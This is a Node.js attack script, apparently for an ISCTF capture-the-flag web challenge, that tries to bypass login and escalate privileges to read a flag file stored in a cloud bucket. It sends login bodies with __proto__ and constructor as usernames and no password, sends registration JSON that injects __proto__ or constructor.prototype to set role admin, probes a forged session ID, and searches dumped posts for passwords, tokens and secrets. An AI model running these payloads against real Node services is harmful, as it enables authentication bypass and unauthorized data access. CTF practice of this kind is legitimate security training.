import { req, register } from './cli.mjs';
import fs from 'fs';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 90);
const raw = (path, body, sid) => req(path, { method: 'POST', body, headers: { 'Content-Type': 'application/json' }, sid });

async function tryLogin(label, body, sid) {
  const r = await raw('/api/login', body, sid);
  let me = { text: '-', status: '-' };
  if (r.sid) me = await req('/api/me', { sid: r.sid });
  let cos = { status: '-', text: '' };
  if (r.sid) cos = await req(P, { sid: r.sid });
  console.log(String(r.status).padEnd(4), label.padEnd(52), '|', r.text.slice(0, 60).padEnd(62), '| me:', me.status, me.text.slice(0, 60).padEnd(50), '| cos:', cos.status, code(cos.text).slice(0, 18));
  return { r, me, cos };
}

console.log('=== 1. inherited-key login without password ===');
for (const u of ['__proto__', 'constructor', 'prototype'])
  await tryLogin(`{"username":"${u}"}  (no password)`, `{"username":"${u}"}`);
await tryLogin('__proto__ password:null', '{"username":"__proto__","password":null}');
await tryLogin('__proto__ password:{}', '{"username":"__proto__","password":{}}');
await tryLogin('__proto__ password:[]', '{"username":"__proto__","password":[]}');
await tryLogin('constructor no password', '{"username":"constructor"}');
await tryLogin('constructor password:null', '{"username":"constructor","password":null}');

console.log('\n=== 2. prototype pollution via register body (raw JSON, real __proto__ own key) ===');
const pol = [
  ['{"username":"p1","password":"Passw0rd!","__proto__":{"role":"admin"}}', 'p1'],
  ['{"username":"p2","password":"Passw0rd!","__proto__":{"role":"admin","isAdmin":true}}', 'p2'],
  ['{"username":"p3","password":"Passw0rd!","constructor":{"prototype":{"role":"admin"}}}', 'p3'],
];
for (const [b, u] of pol) {
  const r = await raw('/api/register', b);
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  const me = sid ? await req('/api/me', { sid }) : { text: '-' };
  const cos = sid ? await req(P, { sid }) : { status: '-' };
  console.log('  reg', u, r.status, '| me:', me.text.slice(0, 70), '| cos:', cos.status, code(cos.text || ''));
}

console.log('\n=== 3. does global pollution show up for a bogus sid? ===');
const bogus = 'f'.repeat(32);
const bm = await req('/api/me', { sid: bogus });
const bc = await req(P, { sid: bogus });
console.log('  bogus sid me:', bm.status, bm.text.slice(0, 60), '| cos:', bc.status, code(bc.text));

console.log('\n=== 4. grep full dump for secrets ===');
const all = JSON.parse(fs.readFileSync('_all_posts.json', 'utf8'));
const uniq = [...new Set(all.map(p => p.content))];
console.log('  unique contents:', uniq.length);
const pat = /pass|密码|admin|flag|ISCTF|cos|桶|口令|token|secret|key/i;
for (const c of uniq) if (pat.test(c) && !/2026 年了/.test(c)) console.log('  HIT:', c.slice(0, 200));
const keys = new Set();
for (const p of all) Object.keys(p).forEach(k => keys.add(k));
console.log('  post keys:', [...keys].join(','));

console.log('\n=== 5. author field of post 2026 vs session username ===');
console.log('  ', JSON.stringify(all.find(p => p.page === 2026)));
